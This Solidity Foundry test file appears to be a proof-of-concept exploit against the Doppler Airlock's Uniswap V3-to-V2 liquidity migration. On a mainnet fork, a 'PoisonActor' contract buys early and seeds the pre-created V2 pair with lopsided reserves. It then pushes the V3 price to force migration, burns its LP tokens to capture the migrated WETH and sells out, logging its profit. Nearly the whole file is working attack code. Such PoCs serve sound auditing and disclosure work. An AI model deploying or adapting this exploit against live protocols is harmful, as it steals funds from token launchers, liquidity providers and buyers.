// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import { Test } from "forge-std/Test.sol";

import { IUniswapV3Factory } from "@v3-core/interfaces/IUniswapV3Factory.sol";
import { IUniswapV3Pool } from "@v3-core/interfaces/IUniswapV3Pool.sol";
import { ISwapRouter } from "@v3-periphery/interfaces/ISwapRouter.sol";
import { TickMath } from "@v4-core/libraries/TickMath.sol";

import { Airlock, CreateParams, ModuleState } from "src/Airlock.sol";
import { TopUpDistributor } from "src/TopUpDistributor.sol";
import { GovernanceFactory } from "src/governance/GovernanceFactory.sol";
import {
    InitData as V3InitData,
    LockableUniswapV3Initializer,
    PoolStatus as V3PoolStatus
} from "src/initializers/LockableUniswapV3Initializer.sol";
import { IGovernanceFactory } from "src/interfaces/IGovernanceFactory.sol";
import { ILiquidityMigrator } from "src/interfaces/ILiquidityMigrator.sol";
import { IPoolInitializer } from "src/interfaces/IPoolInitializer.sol";
import { ITokenFactory } from "src/interfaces/ITokenFactory.sol";
import { IUniswapV2Factory } from "src/interfaces/IUniswapV2Factory.sol";
import { IUniswapV2Router02 } from "src/interfaces/IUniswapV2Router02.sol";
import { UniswapV2MigratorSplit } from "src/migrators/UniswapV2MigratorSplit.sol";
import { DopplerERC20V1Factory } from "src/tokens/DopplerERC20V1Factory.sol";
import { BeneficiaryData } from "src/types/BeneficiaryData.sol";

import { dopplerERC20V1FactoryData, predictDopplerERC20V1Address } from "test/shared/DopplerERC20V1FactoryHelper.sol";

import {
    UNISWAP_V2_FACTORY_MAINNET,
    UNISWAP_V2_ROUTER_MAINNET,
    UNISWAP_V3_FACTORY_MAINNET,
    UNISWAP_V3_ROUTER_MAINNET,
    WETH_MAINNET
} from "test/shared/Addresses.sol";

interface IERC20Minimal {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH9 is IERC20Minimal {
    function deposit() external payable;
}

interface IUniswapV2PairMinimal {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function mint(address) external returns (uint256 liquidity);
    function burn(address) external returns (uint256 amount0, uint256 amount1);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

contract PoisonActor {
    address public immutable weth;
    address public immutable v3Router;
    address public immutable v2Router;

    constructor(address _weth, address _v3Router, address _v2Router) {
        weth = _weth;
        v3Router = _v3Router;
        v2Router = _v2Router;
    }

    receive() external payable { }

    function wrapETH() external payable {
        IWETH9(weth).deposit{ value: msg.value }();
    }

    function buyAssetToMoveTick(
        address asset,
        uint24 fee,
        bool isToken0,
        int24 targetTick,
        int24 tickSpacing,
        uint256 amountIn
    ) public returns (uint256 assetOut) {
        IERC20Minimal(weth).approve(v3Router, type(uint256).max);

        int24 limitTick = isToken0 ? targetTick + tickSpacing : targetTick - tickSpacing;

        assetOut = ISwapRouter(v3Router)
            .exactInputSingle(
                ISwapRouter.ExactInputSingleParams({
                tokenIn: weth,
                tokenOut: asset,
                fee: fee,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: TickMath.getSqrtPriceAtTick(limitTick)
            })
            );
    }

    function poisonV2Pair(
        address pair,
        address asset,
        uint256 wethAmount,
        uint256 assetAmount
    ) public returns (uint256 lpMinted) {
        IERC20Minimal(weth).transfer(pair, wethAmount);
        IERC20Minimal(asset).transfer(pair, assetAmount);

        lpMinted = IUniswapV2PairMinimal(pair).mint(address(this));
    }

    function burnAllV2Lp(address pair) public returns (uint256 amount0, uint256 amount1) {
        uint256 lp = IUniswapV2PairMinimal(pair).balanceOf(address(this));
        IUniswapV2PairMinimal(pair).transfer(pair, lp);
        (amount0, amount1) = IUniswapV2PairMinimal(pair).burn(address(this));
    }

    function sellAllAssetToV2(address asset) public returns (uint256 wethOut) {
        uint256 assetBalance = IERC20Minimal(asset).balanceOf(address(this));

        if (assetBalance == 0) {
            return 0;
        }

        IERC20Minimal(asset).approve(v2Router, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = asset;
        path[1] = weth;

        uint256 wethBefore = IERC20Minimal(weth).balanceOf(address(this));

        IUniswapV2Router02(v2Router).swapExactTokensForTokens(assetBalance, 0, path, address(this), block.timestamp);

        uint256 wethAfter = IERC20Minimal(weth).balanceOf(address(this));
        wethOut = wethAfter - wethBefore;
    }
}

contract V3V2PairReservePoisoningPoC is Test {
    Airlock internal airlock;
    DopplerERC20V1Factory internal tokenFactory;
    GovernanceFactory internal governanceFactory;
    LockableUniswapV3Initializer internal initializer;
    TopUpDistributor internal topUpDistributor;
    UniswapV2MigratorSplit internal v2Migrator;

    uint24 internal constant V3_FEE = 100;

    int24 internal constant TICK_LOWER = -60;
    int24 internal constant TICK_UPPER = 0;
    int24 internal constant ATTACKER_EARLY_BUY_TARGET = -30;
    int24 internal constant ORGANIC_PREFILL_TARGET = -59;

    uint256 internal constant INITIAL_SUPPLY = 10 ether;
    uint256 internal constant TOKENS_ON_CURVE = 10 ether;
    uint256 internal constant MAX_SHARE_TO_BE_SOLD = 500_000_000_000_000_000; // 50%

    uint256 internal constant ORGANIC_BUYER_CAPITAL = 50 ether;
    uint256 internal constant ATTACKER_CAPITAL = 20 ether;

    address internal asset;
    address internal v3Pool;
    address internal v2Pool;
    bool internal assetIsToken0;
    int24 internal farTick;
    int24 internal tickSpacing;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_MAINNET_RPC_URL"), 21_093_509);

        airlock = new Airlock(address(this));
        tokenFactory = new DopplerERC20V1Factory(address(airlock));
        governanceFactory = new GovernanceFactory(address(airlock));

        initializer = new LockableUniswapV3Initializer(address(airlock), IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET));

        topUpDistributor = new TopUpDistributor(address(airlock));

        v2Migrator = new UniswapV2MigratorSplit(
            address(airlock), IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET), topUpDistributor, WETH_MAINNET
        );

        address[] memory modules = new address[](4);
        modules[0] = address(tokenFactory);
        modules[1] = address(governanceFactory);
        modules[2] = address(initializer);
        modules[3] = address(v2Migrator);

        ModuleState[] memory states = new ModuleState[](4);
        states[0] = ModuleState.TokenFactory;
        states[1] = ModuleState.GovernanceFactory;
        states[2] = ModuleState.PoolInitializer;
        states[3] = ModuleState.LiquidityMigrator;

        airlock.setModuleState(modules, states);
    }

    function test_v2PairReservePoisoning_indirectProfitPath() public {
        _createPoolAndCacheState();

        require(!assetIsToken0, "targeted test expects asset token1");

        PoisonActor attacker = _newFundedActor(ATTACKER_CAPITAL);
        PoisonActor organicBuyer = _newFundedActor(ORGANIC_BUYER_CAPITAL);

        uint256 attackerStartWeth = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        emit log_string("========== SETUP ==========");
        emit log_named_address("asset", asset);
        emit log_named_address("v3Pool", v3Pool);
        emit log_named_address("v2Pool", v2Pool);
        emit log_named_int("farTick", farTick);
        emit log_named_int("tickSpacing", tickSpacing);

        // Step 1: attacker buys early asset before victims push price.
        uint256 earlyInput = _findMinimumInputToReachTick(attacker, ATTACKER_EARLY_BUY_TARGET, ATTACKER_CAPITAL);

        uint256 earlyAssetBought = attacker.buyAssetToMoveTick(
            asset, V3_FEE, assetIsToken0, ATTACKER_EARLY_BUY_TARGET, tickSpacing, earlyInput
        );

        emit log_string("========== ATTACKER EARLY BUY ==========");
        emit log_named_decimal_uint("earlyInput_WETH", earlyInput, 18);
        emit log_named_decimal_uint("earlyAssetBought", earlyAssetBought, 18);

        // Step 2: organic buyers push close to migration.
        uint256 organicInput = _findMinimumInputToReachTick(organicBuyer, ORGANIC_PREFILL_TARGET, ORGANIC_BUYER_CAPITAL);

        organicBuyer.buyAssetToMoveTick(asset, V3_FEE, assetIsToken0, ORGANIC_PREFILL_TARGET, tickSpacing, organicInput);

        (, int24 tickAfterOrganic,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        emit log_string("========== ORGANIC PREFILL ==========");
        emit log_named_decimal_uint("organicInput_WETH_not_attacker_cost", organicInput, 18);
        emit log_named_int("tickAfterOrganic", tickAfterOrganic);

        // Still not migratable.
        vm.expectRevert();
        airlock.migrate(asset);

        // Step 3: attacker poisons the already-created V2 pair.
        //
        // Intention: make pair asset-heavy / WETH-light.
        // Then migration's WETH side becomes excess value captured by old LP.
        uint256 attackerAssetBal = IERC20Minimal(asset).balanceOf(address(attacker));

        uint256 seedAsset = attackerAssetBal * 90 / 100;
        uint256 seedWeth = 0.001 ether;

        uint256 poisonLp = attacker.poisonV2Pair(v2Pool, asset, seedWeth, seedAsset);

        emit log_string("========== POISON V2 PAIR ==========");
        emit log_named_decimal_uint("seedWETH", seedWeth, 18);
        emit log_named_decimal_uint("seedAsset", seedAsset, 18);
        emit log_named_uint("attackerPoisonLP", poisonLp);
        _logV2Reserves();

        // Step 4: attacker tips the final tick.
        uint256 tipInput = _findMinimumInputToReachTick(attacker, farTick, ATTACKER_CAPITAL);

        uint256 tipAssetBought =
            attacker.buyAssetToMoveTick(asset, V3_FEE, assetIsToken0, farTick, tickSpacing, tipInput);

        (, int24 tickAfterTip,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        emit log_string("========== ATTACKER FINAL TIP ==========");
        emit log_named_decimal_uint("tipInput_WETH", tipInput, 18);
        emit log_named_decimal_uint("tipAssetBought", tipAssetBought, 18);
        emit log_named_int("tickAfterTip", tickAfterTip);

        require(tickAfterTip <= farTick, "did not reach migration tick");

        // Step 5: migrate into poisoned V2 pair.
        airlock.migrate(asset);

        emit log_string("========== V2 AFTER MIGRATION INTO POISONED PAIR ==========");
        _logV2Reserves();

        // Step 6: attacker burns old LP and captures donated migration value.
        (uint256 burn0, uint256 burn1) = attacker.burnAllV2Lp(v2Pool);

        emit log_string("========== ATTACKER BURNS POISON LP ==========");
        emit log_named_decimal_uint("burnAmount0", burn0, 18);
        emit log_named_decimal_uint("burnAmount1", burn1, 18);

        // Step 7: sell all remaining asset to WETH.
        uint256 wethOutFromSell = attacker.sellAllAssetToV2(asset);

        uint256 attackerEndWeth = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));
        uint256 attackerEndAsset = IERC20Minimal(asset).balanceOf(address(attacker));

        int256 pnl = int256(attackerEndWeth) - int256(attackerStartWeth);

        emit log_string("========== FINAL RESULT ==========");
        emit log_named_decimal_uint("wethOutFromFinalAssetSell", wethOutFromSell, 18);
        emit log_named_decimal_uint("attackerStartWETH", attackerStartWeth, 18);
        emit log_named_decimal_uint("attackerEndWETH", attackerEndWeth, 18);
        emit log_named_decimal_uint("attackerEndAsset", attackerEndAsset, 18);
        emit log_named_int("FINAL_PNL_RAW", pnl);

        if (pnl > 0) {
            emit log_named_string("PROFITABLE", "YES");
            emit log_named_decimal_uint("profit_WETH", uint256(pnl), 18);
        } else {
            emit log_named_string("PROFITABLE", "NO");
            emit log_named_decimal_uint("loss_WETH", uint256(-pnl), 18);
        }
    }

    function _createPoolAndCacheState() internal {
        tickSpacing = IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET).feeAmountTickSpacing(V3_FEE);
        require(tickSpacing == 1, "fee 100 not enabled");

        bytes32 salt = _findSaltForAssetToken1(999_999);
        address predictedAsset = predictDopplerERC20V1Address(tokenFactory, salt);

        CreateParams memory params = CreateParams({
            initialSupply: INITIAL_SUPPLY,
            numTokensToSell: TOKENS_ON_CURVE,
            numeraire: WETH_MAINNET,
            tokenFactory: ITokenFactory(tokenFactory),
            tokenFactoryData: dopplerERC20V1FactoryData(
                "V2 Poison PoC", "V2P", "TOKEN_URI", 0, 0, address(0), new address[](0)
            ),
            governanceFactory: IGovernanceFactory(governanceFactory),
            governanceFactoryData: abi.encode("V2 Poison PoC", 7200, 50_400, 0),
            poolInitializer: IPoolInitializer(initializer),
            poolInitializerData: abi.encode(
                V3InitData({
                    fee: V3_FEE,
                    tickLower: TICK_LOWER,
                    tickUpper: TICK_UPPER,
                    numPositions: 1,
                    maxShareToBeSold: MAX_SHARE_TO_BE_SOLD,
                    beneficiaries: new BeneficiaryData[](0)
                })
            ),
            liquidityMigrator: ILiquidityMigrator(v2Migrator),
            liquidityMigratorData: abi.encode(address(0), uint256(0)),
            integrator: address(0),
            salt: salt
        });

        (address createdAsset, address createdPool,,,) = airlock.create(params);

        asset = createdAsset;
        v3Pool = createdPool;

        require(asset == predictedAsset, "asset mismatch");

        v2Pool = IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET).getPair(asset, WETH_MAINNET);
        require(v2Pool != address(0), "v2 pool not created");

        (
            address stateAsset,
            address stateNumeraire,
            int24 storedTickLower,
            int24 storedTickUpper,,,
            V3PoolStatus status
        ) = initializer.getState(v3Pool);

        require(stateAsset == asset, "bad state asset");
        require(stateNumeraire == WETH_MAINNET, "bad state numeraire");
        require(status == V3PoolStatus.Initialized, "pool not initialized");

        assetIsToken0 = asset == IUniswapV3Pool(v3Pool).token0();
        farTick = assetIsToken0 ? storedTickUpper : storedTickLower;
    }

    function _findMinimumInputToReachTick(
        PoisonActor actor,
        int24 targetTick,
        uint256 maxCapital
    ) internal returns (uint256 minimumInput) {
        uint256 high = 1 wei;

        for (uint256 i; i < 128; ++i) {
            if (_reachesTick(actor, targetTick, high)) {
                break;
            }

            require(high <= maxCapital / 2, "maxCapital too low for target tick");
            high *= 2;
        }

        uint256 low = 1;

        for (uint256 i; i < 72; ++i) {
            uint256 mid = (low + high) / 2;

            if (_reachesTick(actor, targetTick, mid)) {
                high = mid;
            } else {
                low = mid + 1;
            }
        }

        minimumInput = high;
    }

    function _reachesTick(PoisonActor actor, int24 targetTick, uint256 amountIn) internal returns (bool) {
        uint256 snap = vm.snapshotState();

        actor.buyAssetToMoveTick(asset, V3_FEE, assetIsToken0, targetTick, tickSpacing, amountIn);

        (, int24 tickAfter,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        vm.revertToState(snap);

        if (assetIsToken0) {
            return tickAfter >= targetTick;
        }

        return tickAfter <= targetTick;
    }

    function _newFundedActor(uint256 amount) internal returns (PoisonActor actor) {
        actor = new PoisonActor(WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        vm.deal(address(actor), amount);
        actor.wrapETH{ value: amount }();
    }

    function _findSaltForAssetToken1(uint256 start) internal view returns (bytes32) {
        for (uint256 i; i < 10_000; ++i) {
            bytes32 salt = bytes32(start + i);
            address predicted = predictDopplerERC20V1Address(tokenFactory, salt);

            if (predicted > WETH_MAINNET) {
                return salt;
            }
        }

        revert("no token1 salt found");
    }

    function _logV2Reserves() internal {
        IUniswapV2PairMinimal pair = IUniswapV2PairMinimal(v2Pool);

        (uint112 reserve0, uint112 reserve1,) = pair.getReserves();

        emit log_named_address("v2Token0", pair.token0());
        emit log_named_address("v2Token1", pair.token1());
        emit log_named_decimal_uint("v2Reserve0", uint256(reserve0), 18);
        emit log_named_decimal_uint("v2Reserve1", uint256(reserve1), 18);
        emit log_named_uint("v2TotalSupply", pair.totalSupply());
    }
}
